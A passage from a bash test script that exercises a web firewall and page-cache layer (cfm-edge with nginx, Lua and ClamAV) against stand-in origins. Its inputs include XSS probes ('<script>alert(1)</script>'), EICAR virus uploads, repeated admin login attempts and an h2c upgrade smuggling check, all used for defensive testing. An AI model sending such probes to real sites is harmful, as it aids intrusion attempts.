        local n; n="$(bo_ask "$1" "$2" no http:9080 "$3" "$4" | grep -oiE 'location: [^|]+' | sed 's/.*next=//' || true)"; printf '%b' "${n//%/\\x}"
    }
    bo_round() {    # <path> <arguments> <solved when it comes back> <arguments then>
        local h n; bo_i=$((bo_i + 1))
        for h in off on whole; do
            n="$(bo_next $h $bo_i "$1" "$2")"
            { bo_ask $h 99 yes http:9080 "$n" ""; bo_ask $h $bo_i "$3" http:9080 "$n" "${4:-}"; bo_ask $h $bo_i "$3" http:9080 "$n" ""; } | bo_same $h | sed "s#^#$bo_i back $1: #" >>"$R/bo.a.$h"
        done
    }
    bo_round '/contact.php?a=%22' "-A unsolved -d 'name=a&text=%CE%B1+b'" yes
    bo_round '/f/%CE%B1%CE%B2.php?x=1&y=%20z' "-A unsolved -H 'Content-Type: application/json' --data-binary @\$B/z40" yes
    bo_round /ticket "-A unsolved -F \"f=@\$B/a.txt\" -F text=x" yes
    bo_round /ticket "-A unsolved -F \"f=@\$B/a.txt\" -F text=x" no "-A unsolved"
    bo_round /p "-d 'q=<script>alert(1)</script>'" yes
    bo_round /p "-d 'q=<script>alert(1)</script>'" no
    bo_round /wp-login.php "-A unsolved -d 'log=admin&pwd=x'" yes
    # logins without end, of a client who has solved a challenge; the one that came back passes, and no second one
    bo_i=$((bo_i + 1))
    for h in off on whole; do
        bo_b=()
        for _ in 1 2; do bo_b+=("$(bo_next $h $bo_i /wp-login.php "-A unsolved -d 'log=admin&pwd=x'")"); done
        { for _ in $(seq 1 14); do bo_ask $h $bo_i yes http:9080 /wp-login.php "-d 'log=admin&pwd=x'"; done; for n in "${bo_b[@]}"; do bo_ask $h $bo_i yes http:9080 "$n" ""; done; } \
            | bo_same $h | sed "s#^#$bo_i logins: #" >>"$R/bo.a.$h"
    done
    # visitors who wait for ClamAV
    bo_up inline
    while read -r bo_path bo_more; do for bo_solved in no yes; do bo_all $bo_solved "$bo_path" "$bo_more"; done; done <<'EOF'
/upload.php -F "f=@$B/a.txt" -F 'b=1'
/upload -F "f=@$B/virus.txt;filename=\"a b.txt\""
/upload.php -F "f=@$B/virus.bin"
/upload.php?q=<script>alert(1)</script> -F "f=@$B/virus.txt"
/upload?q=<script>alert(1)</script> -F "f=@$B/a.txt"
/upload -F 'b=EICAR'
/raw -X PUT -H 'Content-Type: image/png' -d EICAR
EOF
    sleep 1
    # A body that the client sent chunked goes on with a Content-Length where nginx had all of it when it asked the site, and chunked where not (ngx_http_proxy_module.c, reading_body):
    # that is the machine's load, and no mode's doing. So which of the two it was is left out, and that there was one of them, and one only, is kept.
    bo_framed() { awk '/ \/(x\.zip|contact(\.php)?) HTTP.* (600000|6) [0-9a-f]+$/ { n = gsub(/[|](content-length=[0-9]+|transfer-encoding=chunked)/, ""); $0 = $0 " framed=" n } { print }'; }
    bo_json() { while IFS= read -r l; do printf '%s %s\n' "${l%%\{*}" "$(tr '{},' '\n\n\n' <<<"${l#*\{}" | grep . | LC_ALL=C sort | paste -sd, -)"; done; }
    for h in off on whole; do
        # (curl has another boundary each time, and so the body another sum)
        grep -aF "$h.example.com" "$B/logs/o.log" | bo_same $h | bo_framed | sed -E 's/x-request-id=[0-9a-f]+/x-request-id=ID/g; /boundary=/s/ [0-9a-f]{32}$/ SUM/; s/boundary=-*[A-Za-z0-9]+/boundary=B/' | LC_ALL=C sort >"$R/bo.o.$h" || true
        grep -avF ' /nginx/waf/stats ' "$B/logs/t.log" | grep -aF "\"$h.example.com\"" | sed -E 's/boundary=-*[A-Za-z0-9]+/boundary=B/' | bo_same $h | bo_json | LC_ALL=C sort >"$R/bo.t.$h" || true
        { grep -aF "host=$h.example.com" "$B/logs/s.log" || true; cat "$B"/scan/*.note "$B"/inline/*.note 2>/dev/null | sed 's/}{/}\n{/g' | grep -aF "\"$h.example.com\"" || true; } | sed -E 's/(file=[0-9]+) [0-9a-f]{32}/\1/' | bo_same $h | bo_json | LC_ALL=C sort >"$R/bo.s.$h"
        tail -n "+$((bo_lines + 1))" "$R/logs/access.log" | grep -aF " host=$h.example.com " | grep -aoE " (client|method|uri|status|up|pass|mwhy|sch|xfp_out|ucache)=(\"[^\"]*\"|[^ ]*)" | paste -sd' ' | sed 's/  client=/\n client=/g' \
            | bo_same $h | LC_ALL=C sort >"$R/bo.l.$h" || true
        tail -n "+$((bo_errs + 1))" "$R/logs/error.log" | grep -aE "host: \"$h\.example\.com" | grep -aoE '\[(info|warn|notice|error)\].*(\[cfm\] (waf_|login_|cart_|block|challenge|throttle|clam|post_res).*|\[cfm_waf\] evidence.*), client: ' \
            | sed -E 's/^(\[[a-z]+\]).*(\[cfm(_waf)?\] )/\1 \2/; s/(, client: ).*//; s/ while .*//; s/ by=cfm-edge$//' | bo_same $h | LC_ALL=C sort >"$R/bo.e.$h" || true
    done
    bo_1="$(bo_flow)"
    for h in on whole; do for x in "a the answers 120" "o what the site gets 75" "t what the daemon hears 40" "s what ClamAV gets 22" "l the access log 130" "e the error log 45"; do
        bo_f="${x%% *}"; x="${x#* }"
        check "with a body: ${x% *}, by cfm.lua alone and $h ($(wc -l <"$R/bo.$bo_f.$h"))" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge "$3" ]' _ "$R/bo.$bo_f.off" "$R/bo.$bo_f.$h" "${x##* }"
        [ "$(cat "$R/bo.$bo_f.off")" = "$(cat "$R/bo.$bo_f.$h")" ] || LC_ALL=C sort "$R/bo.$bo_f.off" "$R/bo.$bo_f.$h" | uniq -u | head -8 | cut -c1-900 | sed 's/^/        /'
    done; done
    check "with a body: one that came chunked reaches the site with one length, by all three" \
        bash -c '[ "$(cat "$@" | grep -c " framed=1$")" -ge 12 ] && ! cat "$@" | grep " framed=" | grep -qv " framed=1$"' _ "$R/bo.o.off" "$R/bo.o.on" "$R/bo.o.whole"
    # every end was there, or it proves nothing
    for x in 'HTTP/[0-9.]+ 403.*x-cfm-action: block(\||$)' 'x-cfm-action: block_pc' 'x-cfm-action: challenge(\||$)' 'x-cfm-action: logonly(\||$)' 'x-cfm-action: logonly_pc' 'HTTP/[0-9.]+ 303.*x-cfm-action: challenge_resume' \
        'x-cfm-action: clam_block' 'x-cfm-action: block_replayed' 'logins: .*login_capped_pc' 'back .*allow_cookie.*the site' 'set-cookie: cfm_clearance=ANOTHER.*allow_cookie'; do
        check "with a body: there was one of: $x" grep -qiE "$x" "$R/bo.a.whole"
    done
    check "with a body: nothing of a scan is left" bash -c '! ls "$1" "$2" | grep -q upload_' _ "$bo_pend" "$R/lib/scanner/pending"
    echo "  ends: $(grep -oiE 'x-cfm-action: [a-z_]+' "$R/bo.a.whole" | tr 'A-Z' 'a-z' | sort | uniq -c | awk '{ printf "%s %s, ", $3, $1 }')"
    echo "  $bo_1"
    bo_d() { echo $(($(bo_n "$bo_1" "$1") - $(bo_n "$bo_0" "$1"))); }
    check "with a body: compared, all would have been the same here ($(bo_d body_same), $(bo_d body_differ) not; hits $(bo_d hit_same), $(bo_d hit_differ) not)" \
        test "$(bo_d body_same)" -ge 90 -a "$(bo_d body_differ)" = 0 -a "$(bo_d hit_same)" -ge 20 -a "$(bo_d hit_differ)" = 0
    [ "$(bo_d body_differ)$(bo_d hit_differ)" = 00 ] || grep -ahoE '(body|hit)_differ in=[^ ]* ?(rule=[0-9]*)?' "$R"/logs/error.log | sort | uniq -c | sort -rn | head -12 | sed 's/^/        /'
    check "with a body: cfm-edge did its own ($(bo_d body_read) read, $(bo_d body_kept) kept, $(bo_d body_back) back, $(bo_d scan_asked) waited, $(bo_d get_failed) failed; left:$(for x in body form hit busy verdict waf_settings; do echo -n " $x $(bo_d left_$x)"; done))" \
        test "$(bo_d body_read)" -ge 75 -a "$(bo_d body_kept)" -ge 9 -a "$(bo_d body_back)" -ge 8 -a "$(bo_d scan_asked)" -ge 10 -a "$(bo_d scan_none)" = 0 -a "$(bo_d get_failed)" = 0 -a "$(bo_d left_verdict)" = 0 -a "$(bo_d left_busy)" = 0
    "$BIN" -p "$B/" -c "$B/nginx.conf" -s stop; sleep 0.5; rm -f "$bo_live" "$R/spare/cfm_nginx.sock"
    mid_check "with a body" 100 "$bo_tok"
    else bad "with a body: the stand-ins do not start"; sed 's/^/        /' "$R/bod/start.log"; fi
    rmdir "$bo_pend" /var/lib/cfm/scanner || bad "with a body: $bo_pend is not empty"
    cp "$R/bo.up" "$UP.conf"; cp "$R/bo.conf" "$R/conf/nginx.conf"
    rm -f "$R/conf/cfm-middle.conf" "$R/conf/cfm-post.conf" "$R/lib/edge-node.policy" "$R/lib/edge-tables.bin" "$R/lib/waf-excludes.policy" "$R/conf/cfm-flow.conf" "$R/conf/cfm-ask.conf" "$R/lib/lua/cfm_bridge_token.lua"
    fi
fi

# The Site Cache with cfm-edge's own rules deciding, through CFM's real configuration: the
# Lua has no policy of its own (nor, in a CFM from before S5, a daemon to give it one), so what is stored is
# cfm-edge's doing. An origin whose every answer is another one shows what came from a copy.
if [ -n "${SC:-}" ]; then
    sc_tok="site-cache-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$sc_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    mkdir -p "$R/origin2/logs"
    cat >"$R/origin2/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/origin2/nginx.pid;
error_log $R/origin2/error.log;
events {}
http {
    access_log off;
    server {
        listen 127.0.0.1:80;
        listen 127.0.0.1:443 ssl;
        ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
        ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
        location / { return 200 "\$request_id\n"; }
        location /ad { add_header Set-Cookie "_ga=1; path=/"; return 200 "\$request_id\n"; }
        location /own { add_header Set-Cookie "PHPSESSID=1; path=/"; return 200 "\$request_id\n"; }
        location /turn { if (-f $R/origin2/turned) { add_header Set-Cookie "PHPSESSID=1; path=/"; } return 200 "\$request_id\n"; }
        location /late { if (-f $R/origin2/late) { add_header Set-Cookie "PHPSESSID=1; path=/"; } return 200 "\$request_id\n"; }
        location /told { return 200 "\$request_id [\$http_cookie]\n"; }
        location /who { return 200 "\$server_port:\$connection:\$connection_requests \$host\n"; }
        location /product { add_header Set-Cookie "woocommerce_recently_viewed=7; path=/"; return 200 "\$request_id [\$http_cookie]\n"; }
        location /private { add_header Cache-Control "private"; return 200 "\$request_id\n"; }
        location /asleep { if (-f $R/origin2/awake) { add_header Set-Cookie "PHPSESSID=1; path=/"; } add_header Set-Cookie "_ga=2; path=/"; return 200 "\$request_id\n"; }
        location /aslip { if (-f $R/origin2/awake) { return 404; } return 200 "\$request_id\n"; }
        location /both { add_header Set-Cookie "_fbp=1; path=/"; add_header Set-Cookie "PHPSESSID=1; path=/"; add_header Set-Cookie "_ga=1; path=/"; return 200 "\$request_id\n"; }
        location /missing { return 404; }
        location /ill { return 503; }
        location /longname { add_header Set-Cookie "a_session_by_a_name_that_is_cut_short=1; path=/"; return 200 "\$request_id\n"; }
        # answers a WebSocket handshake it can read, then says one thing through the tunnel
        location /ws { content_by_lua_block {
            if ngx.var.http_upgrade ~= "websocket" or ngx.var.http_connection ~= "upgrade" then
                return ngx.say("no handshake: ", ngx.var.http_upgrade or "-", "/", ngx.var.http_connection or "-")
            end
            ngx.status = 101
            ngx.header["Upgrade"] = "websocket"
            ngx.header["Connection"] = "Upgrade"
            ngx.send_headers(); ngx.flush(true)
            local s = ngx.req.socket(true)
            s:send("through the tunnel\n")
        } }
    }
}
EOF
    if "$BIN" -p "$R/origin2/" -c "$R/origin2/nginx.conf" 2>"$R/origin2/start.log"; then
        sc_get() { curl -sk --max-time 8 --interface 127.0.0.77 --resolve example.com:9043:127.0.0.1 -H 'CF-Connecting-IP: 203.0.113.90' -H 'Accept-Encoding: gzip' "https://example.com:9043$1" "${@:2}" || true; }
        # copy PATH...: "copy" when two requests for it get one answer, else "site"
        sc_two() { local a b; a="$(sc_get "$@")"; b="$(sc_get "$@")"; if [ -z "$a" ] || [ -z "$b" ]; then echo none; elif [ "$a" = "$b" ]; then echo copy; else echo site; fi; }
        sc_seen() { curl -s -m 5 -H "X-CFM-Token: $sc_tok" http://127.0.0.1:9080/cfm-admin/native-stats || true; }
        # SITE_CACHE, and who decides (a CFM from before S5 reads that)
        sc_native() { printf 'return { site_cache = %s, micro_cache_enforce = true, site_cache_native = %s }\n' "$1" "$2" >"$R/lib/lua/cfm_bridge_config.lua"; chmod a+r "$R/lib/lua/cfm_bridge_config.lua"; "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5; }
        [ ! -e "$R/lib/lua/cfm_bridge_config.lua" ] || cp -p "$R/lib/lua/cfm_bridge_config.lua" "$R/bridge_config.before"
        sc_native false true
        sc_lua="$(sc_two /lua)"
        sc_native true true
        sc_a="$(sc_two /page)"; sc_ad="$(sc_two /ad)"; sc_own="$(sc_two /own)"; sc_priv="$(sc_two /private)"
        # the site's own cookie: the page is remembered, and the next request does not ask the cache
        sc_get /own >/dev/null; sleep 0.3
        sc_mark="$(grep -rhaE ' uri=/own ' "$R/logs" | grep -c 'mwhy="uncacheable:setcookie:PHPSESSID"' || true)"
        # a visitor's consent (Complianz): a copy as for anyone, made without it (a CFM from before that: from the site)
        sc_said=(-H 'Cookie: a=1; cmplz_marketing=allow'); sc_told="$(sc_two /told "${sc_said[@]}")/$(sc_get /told "${sc_said[@]}" | grep -o '\[.*' || true)"
        sc_line="$(sc_get /ad -o /dev/null -D - | grep -ic '^set-cookie:' || true)"
        sc_in="$(sc_two /page -H 'Cookie: wordpress_logged_in_x=1')"; sc_auth="$(sc_two /page -H 'Authorization: x')"
        # (a static file is stored at its second request)
        sc_get /a.css >/dev/null; sc_css="$(sc_two /a.css)"
        # A WebSocket handshake (status, the answer's Upgrade, what came after it), on a site with the page cache on;
        # and an `Upgrade: h2c`, which must not reach the origin: past it the edge would see nothing. That one as a visitor
        # who is logged in: the page cache's location never has an Upgrade, and it is `location /` that must not pass it on.
        ws_ask() { local u; u="$([ "$1" = 9043 ] && echo https || echo http)"
            curl -sk -i -N --http1.1 --max-time 4 --interface 127.0.0.77 --resolve "example.com:$1:127.0.0.1" -H 'CF-Connecting-IP: 203.0.113.90' -H 'Accept-Encoding: gzip' \
                -H 'Connection: Upgrade' -H "Upgrade: $2" -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "${@:3}" "$u://example.com:$1/ws" \
                | tr -d '\r' | grep -iE '^HTTP/|^upgrade:|^through|^no hand' | tr '\n' '|' || true; }
        ws_got="$(ws_ask 9080 websocket) $(ws_ask 9043 websocket)"; ws_in=(-H 'Cookie: wordpress_logged_in_x=1'); ws_h2c="$(ws_ask 9080 h2c "${ws_in[@]}") $(ws_ask 9043 h2c "${ws_in[@]}")"
        # two sites, each asked twice, on both ports: the site's connection and its how-manieth request
        or_ask() { local u h; u="$([ "$1" = 9043 ] && echo https || echo http)"; for h in example.com other.example example.com other.example; do
            curl -sk --max-time 8 --interface 127.0.0.77 --resolve "$h:$1:127.0.0.1" -H 'CF-Connecting-IP: 203.0.113.90' -H 'Accept-Encoding: gzip' "${ws_in[@]}" "$u://$h:$1/who" || true; done; }
        or_80="$(or_ask 9080)"; or_443="$(or_ask 9043)"
        sc_b="$(sc_get /page)"; sc_put 2 1758585600002; sleep 1.5; sc_c="$(sc_get /page)"
        # a lifetime of 7 s, which no location of the configuration has; /shop/ purged alone; and a page
        # that begins to set a cookie: its old copy goes
        sc_put 3 1758585600002 7; sleep 1.5
        sc_shop="$(sc_get /shop/a)"; sc_b1="$(sc_get /b)"; sc_get /turn >/dev/null
        sc_turn() { { grep -rlaE '^KEY: .*/turn$' "$R/cache/cfm_micro_60s" || true; } | wc -l; }
        sc_turn1="$(sc_turn)"
        sc_put 4 1758585600002 7 'p 1758585600003 /shop/*'; sleep 1.5
        [ "$(sc_get /shop/a)" = "$sc_shop" ] && sc_one=kept || sc_one=gone
        [ "$(sc_get /b)" = "$sc_b1" ] && sc_one="$sc_one/kept" || sc_one="$sc_one/gone"
        sleep 4.2; [ "$(sc_get /b)" = "$sc_b1" ] && sc_life=kept || sc_life=gone
        touch "$R/origin2/turned"
        sleep 2.6; [ "$(sc_get /b)" = "$sc_b1" ] && sc_life="$sc_life/kept" || sc_life="$sc_life/gone"
        sc_turned="$(sc_two /turn)/$sc_turn1/$(sc_turn)"
        # an old copy for 30 s after its 5: whoever comes first gets it, and the next one the new
        # page; one that begins to set a cookie is given once more, and never stored
        sc_put 5 1758585600004 5 'o 30'; sleep 1.5
        sc_o1="$(sc_get /old)"; sc_l1="$(sc_get /late)"
        touch "$R/origin2/late"; sleep 7
        sc_o2="$(sc_get /old)"; sc_l2="$(sc_get /late)"; sleep 0.5
        sc_o3="$(sc_get /old)"
        [ -n "$sc_o1" ] && [ "$sc_o1" = "$sc_o2" ] && sc_old=kept || sc_old=gone
        [ "$sc_o2" != "$sc_o3" ] && [ "$sc_o3" = "$(sc_get /old)" ] && sc_old="$sc_old/new" || sc_old="$sc_old/same"
        [ -n "$sc_l1" ] && [ "$sc_l1" = "$sc_l2" ] && sc_late=kept || sc_late=gone
        sc_late="$sc_late/$(sc_two /late)"
        # a trial: every page from the site, its answer whole, and what it would have been in the log line
        sc_files() { { grep -rlaE "^KEY: .*tried" "$R/cache" || true; } | wc -l; }
        sc_put 6 1758585600005 3600 'm 1'; sleep 1.5
        sc_n="$(sc_files)"
        sc_trial="$(sc_two /tried)/$(sc_two '/own?tried')/$(sc_two /tried -H 'Cookie: PHPSESSID=1')"
        sc_trial="$sc_trial/$(sc_get '/ad?tried' -o /dev/null -D - | grep -ic '^set-cookie:' || true)"
        [ "$(sc_files)" -le "$sc_n" ] && sc_trial="$sc_trial/none" || sc_trial="$sc_trial/stored"
        sleep 0.3
        sc_tried="$(grep -rhaE ' uri=/(tried|own\?tried|ad\?tried) ' "$R/logs" | grep -oE 'mwhy="[^"]*"' | sort | uniq -c | awk '{ print $1 $2 }' | tr '\n' ' ' || true)"
        # WooCommerce's "recently viewed" list: from the site as ever, then on a site that ignores it a copy that nobody's list is in
        sc_saw=(-H 'Cookie: a=1; woocommerce_recently_viewed=9')
        sc_put 7 1758585600006 60; sleep 1.5
        sc_viewed="$(sc_two /product "${sc_saw[@]}")"
        sc_put 8 1758585600007 60 'r 1'; sleep 1.5
        # (the answers above are remembered as not to be stored: another page)
        sc_viewed="$sc_viewed/$(sc_two /product/2 "${sc_saw[@]}")/$(sc_get /product/2 | grep -o '\[.*' || true)"
        sc_viewed="$sc_viewed/$(sc_get /product/2 -o /dev/null -D - | grep -ic '^set-cookie:' || true)"
        sc_viewed="$sc_viewed/$(sc_two /product/2 "${sc_saw[@]}" -H 'Cookie: woocommerce_items_in_cart=1')"
        sc_st="$(sc_seen)"
        # The pages of a site by cfm-edge from the first step to the last (NATIVE-FLOW.md, step 5.4), next to those of one that cfm.lua does: the same
        # requests of both, and every header, which answer came from a copy, and the log's line have to be the same.
        pg_all=0; pg_live=/var/run/cfm/cfm_nginx.sock
        if grep -qE '^[[:space:]]*cfm_node[[:space:]]' "$R/conf/nginx.conf" && [ -e "$pg_live" ]; then bad "pages by cfm-edge: $pg_live is there: a live node?"
        elif grep -qE '^[[:space:]]*cfm_node[[:space:]]' "$R/conf/nginx.conf"; then
            mkdir -p "$R/pgd" "$(dirname "$pg_live")"
            cat >"$R/pgd/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/pgd/nginx.pid;
error_log $R/pgd/error.log;
events {}
http { access_log off; default_type application/json; server { listen unix:$pg_live; location / { return 200 '{}'; }
    location = /nginx/decision { return 200 '{"clrrv":0,"ip_action":"allow","vhost_action":"allow"}'; } } }
EOF
            "$BIN" -p "$R/pgd/" -c "$R/pgd/nginx.conf"
            echo "nat.example.com on;" >"$R/conf/cfm-middle.conf"; echo "nattry.example.com on;" >>"$R/conf/cfm-middle.conf"; echo '"~." on;' >"$R/conf/cfm-flow.conf"
            pg_rows="$(printf 's %s\n' 'cookie_refresh 1' 'cookie_life 3600' 'cadence 1' 'policies 1' 'site_cache 1' 'micro_cache 1'; echo 'w on'; echo 'end 7')"; pg_about="3 $(date +%s)"
            printf 'CFMNODE1 %s %s\n%s\n' "$pg_about" "$(printf '%s\n%s\n' "$pg_about" "$pg_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$pg_rows" >"$R/lib/edge-node.policy"; chmod 0644 "$R/lib/edge-node.policy"
            tab_file="$(dirname "$0")/front.bin" tab_at "$(date +%s)" "$R/lib/edge-tables.bin"; wx_put 12 "end 0"
            pg_rows="$(printf 'h %s 1758585600100 1 60 0\n' lua.example.com nat.example.com; printf 'h %s 1758585600101 1 3600 0\nm 1\n' luatry.example.com nattry.example.com; echo 'end 4')"; pg_about="9 $(date +%s)"
            printf 'CFMCACHE1 %s %s\n%s\n' "$pg_about" "$(printf '%s\n%s\n' "$pg_about" "$pg_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$pg_rows" >"$R/lib/site-cache.new"; chmod 0644 "$R/lib/site-cache.new"; mv "$R/lib/site-cache.new" "$R/lib/site-cache.policy"
            # cfm.lua's own way to remember what cannot be stored, its dict: else both sites ask cfm-edge, and a wrong answer is wrong for both
            cp -p "$R/lib/lua/cfm_cache.lua" "$R/cfm_cache.before"; sed -i 's/cfm_cache_marked_v1/cfm_cache_not_there_v1/g' "$R/lib/lua/cfm_cache.lua"
            "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 2.5
            pg_ask() { # host, client, scheme:port, path, more: status and headers, then the answer
                curl -sk -i --max-time 5 --interface 127.0.0.77 --resolve "$1:9080:127.0.0.1" --resolve "$1:9043:127.0.0.1" -H "CF-Connecting-IP: $2" -H 'Accept-Encoding: gzip' "${@:5}" "${3%:*}://$1:${3#*:}$4" | tr -d '\r' \
                    | sed -E "1s/^HTTP.* ([0-9]{3}).*/\1/; /^[Dd]ate:/d; s/${1%%.*}\.example/H.example/g; s/cfm_clearance=[A-Za-z0-9_-]{100,}/cfm_clearance=ANOTHER/" \
                    | awk 'b { print "= " $0; next } /^$/ { b = 1; next } NR == 1 { print; fflush(); next } { print | "LC_ALL=C sort"; } END { close("LC_ALL=C sort") }' | paste -sd'|' || true
            }
            # (each worker's Lua has to have said what the node sets for its WAF)
            for _ in $(seq 60); do pg_ask warm.example.com 203.0.113.95 http:9080 / -o /dev/null >/dev/null; done
            pg_n() { curl -s -m 5 -H "X-CFM-Token: $sc_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' | grep -oE "\"$1\":[0-9]+" | cut -d: -f2 || true; }
            pg_page0="$(pg_n get_page)"; pg_left0="$(pg_n left_pages)"; pg_lines="$(wc -l <"$R/logs/access.log")"
            pg_run() { # host's first label, its site on trial
                local h="$1.example.com" t="$2.example.com" s=https:9043 c="$sc_tok" e m k
                e=$(($(date +%s) + 600)); m="$(printf '1|%s|203.0.113.97|%s|web|bm9uY2U' "$e" "$h" | openssl dgst -sha256 -hmac "$c" -r | cut -d' ' -f1)"
                k="$(printf '{"v":"1","exp":%s,"ip":"203.0.113.97","host":"%s","scope":"web","nonce":"bm9uY2U","hmac":"%s"}' "$e" "$h" "$m" | base64 -w0 | tr '+/' '-_' | tr -d =)"
                while read -r who where path more; do
                    case $who in '' | '#'*) continue ;; esac
                    case $where in try) at=$t ;; *) at=$h ;; esac
                    [ "$where" = http ] && s=http:9080 || s=https:9043
                    args=(); case $more in
                        cleared) args=(-H "Cookie: a=b; cfm_clearance=$k") ;;
                        '') ;;
                        -I | -X*) read -ra args <<<"$more" ;;
                        *) args=(-H "$more") ;;
                    esac
                    printf '%s %s %s [%s] ' "$who" "$where" "$path" "$more"; pg_ask "$at" "203.0.113.$who" "$s" "$path" "${args[@]}"
                    sleep 0.05
                done <<'LIST' | awk 'BEGIN { for (; j < 32; j++) h = h "[0-9a-f]" } { while (match($0, h)) { i = substr($0, RSTART, 32); if (!(i in n)) n[i] = ++k; $0 = substr($0, 1, RSTART - 1) "answer" n[i] substr($0, RSTART + 32) } print }'
96 - /page
96 - /page
98 - /page
96 - /page -I
96 - /head -I
96 - /head
97 - /page cleared
97 - /page cleared
97 - /first cleared
96 - /first
97 - /own/c cleared
96 - /ad
96 - /ad
96 - /own
96 - /own
98 - /own
96 - /missing
98 - /missing
96 - /ill
98 - /ill
96 - /longname
98 - /longname
96 - /private
96 - /private
96 - /page Cookie: wordpress_logged_in_x=1
96 - /page Authorization: Basic eDp5
96 - /page Range: bytes=0-3
96 - /page X-Requested-With: XMLHttpRequest
96 - /page Upgrade: websocket
96 - /told Cookie: a=1; cmplz_marketing=allow
96 - /told Cookie: a=1; cmplz_marketing=allow
96 - /product
96 - /product
96 - /wp-admin/x
96 - /x.php
96 - /x.php
96 - /a.css
96 - /page?a=1
96 - /page?a=1
96 http /page
96 http /page
96 - /page -X POST
96 - /page
96 try /page
96 try /page
96 try /own
96 try /page Cookie: PHPSESSID=1
99 - /page?q=<script>alert(1)</script>
LIST
            }
            pg_run lua luatry >"$R/pg.lua"; pg_run nat nattry >"$R/pg.nat"; sleep 0.3
            pg_log() { tail -n "+$((pg_lines + 1))" "$R/logs/access.log" | grep -aE " host=$1(try)?\.example\.com " | grep -oaE ' (method|uri|status|up|pass|mwhy|ucache|sch|xfp_out)=("[^"]*"|[^ ]*)' | paste -sd' ' | sed 's/  method=/\n method=/g'; }
            pg_log lua >"$R/pg.llua"; pg_log nat >"$R/pg.lnat"
            pg_all="$(wc -l <"$R/pg.lua")"; pg_page="$(($(pg_n get_page) - ${pg_page0:-0}))"; pg_left="$(($(pg_n left_pages) - ${pg_left0:-0}))"
            mv "$R/cfm_cache.before" "$R/lib/lua/cfm_cache.lua"
            # What follows for an answer ($cfm_cache_answers; NATIVE-FLOW.md, "Step 6"): by CFM's Lua alone, by it with cfm-edge's word held against it, by cfm-edge, and by
            # cfm-edge where the request met no Lua either: every header of every answer, every line of the log and the bytes of what is stored have to be the same.
            if grep -qE '^[[:space:]]*map \$host \$cfm_cache_answers ' "$R/conf/nginx.conf"; then
                an_hosts="anl anc ann anm"
                printf '%s off;\n' anl.example.com anltry.example.com anlold.example.com >"$R/conf/cfm-answers.conf"
                printf '%s on;\n' ann.example.com anntry.example.com annold.example.com anm.example.com anmtry.example.com anmold.example.com >>"$R/conf/cfm-answers.conf"
                printf '%s on;\n' anm.example.com anmtry.example.com anmold.example.com >"$R/conf/cfm-middle.conf"
                pg_rows="$(for h in $an_hosts; do printf 'h %s.example.com 1758585600200 1 60 0\nh %stry.example.com 1758585600201 1 3600 0\nm 1\nh %sold.example.com 1758585600202 1 5 0\no 30\n' $h $h $h; done; echo 'end 12')"; pg_about="10 $(date +%s)"
                printf 'CFMCACHE1 %s %s\n%s\n' "$pg_about" "$(printf '%s\n%s\n' "$pg_about" "$pg_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$pg_rows" >"$R/lib/site-cache.new"; chmod 0644 "$R/lib/site-cache.new"; mv "$R/lib/site-cache.new" "$R/lib/site-cache.policy"
                "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 2.5
                for _ in $(seq 60); do pg_ask warm.example.com 203.0.113.95 http:9080 / -o /dev/null >/dev/null; done
                pg_lines="$(wc -l <"$R/logs/access.log")"; an_err="$(wc -l <"$R/logs/error.log")"
                # one of ours, who may see the header (and passes cfm.lua by, which is why each is fetched)
                an_look() { # host's first label
                    local p; while read -r p; do printf 'look %s ' "$p"
                        curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 --resolve "$1$(cut -d: -f1 <<<"$p").example.com:9043:127.0.0.1" -H 'X-CFM-Cache-Debug: 1' -H 'Accept-Encoding: gzip' "https://$1$(cut -d: -f1 <<<"$p").example.com:9043$(cut -d: -f2 <<<"$p")" \
                            | tr -d '\r' | grep -iE '^(HTTP/|x-cfm-cache:|set-cookie:)' | sed 's/^HTTP[^ ]* //' | paste -sd'|' || true
                    done <<<$':/page\n:/own\n:/own\n:/ad\n:/missing\n:/a.css\n:/wp-admin/x\ntry:/page\nold:/page\nnone:/page\n:/__cfm_challenge'
                }
                # an old copy: given at once with the fetch behind it, and gone with a page that sets a cookie now, or is no more
                an_old() { local p; for p in /asleep /aslip /page; do printf 'old %s %s ' "$1" "$p"; pg_ask "$2old.example.com" 203.0.113.96 https:9043 "$p"; done; }
                # what is stored, as it is: the address, the site's headers, the page
                an_files() { { grep -rlaE "^KEY: .*//$1(try|old)?\.example\.com" "$R/cache" || true; } | while read -r f; do
                    echo "$(basename "$(dirname "$(dirname "$(dirname "$f")")")") $(sed -n '/^KEY: /,$p' "$f" | tr -d '\r' | grep -av '^Date: ' | paste -sd'|')"; done | sed -E "s/$1(try|old)?\.example/H\1.example/g; s/[0-9a-f]{32}/ANSWER/g" | LC_ALL=C sort; }
                rm -f "$R/origin2/awake"; an_n() { sed -E "s/$1(try|old|none)?\.example/H\1.example/g" | awk 'BEGIN { for (; j < 32; j++) h = h "[0-9a-f]" } { while (match($0, h)) { i = substr($0, RSTART, 32); if (!(i in n)) n[i] = ++k; $0 = substr($0, 1, RSTART - 1) "answer" n[i] substr($0, RSTART + 32) } print }'; }
                for h in $an_hosts; do { pg_run "$h" "${h}try"; an_look "$h"; } >"$R/an.$h"; an_old 1 "$h" >"$R/an.old.$h"; an_old 2 "$h" >>"$R/an.old.$h"; done
                touch "$R/origin2/awake"; sleep 6.5
                for t in 3 4; do for h in $an_hosts; do an_old "$t" "$h" >>"$R/an.old.$h"; done; sleep 1; done
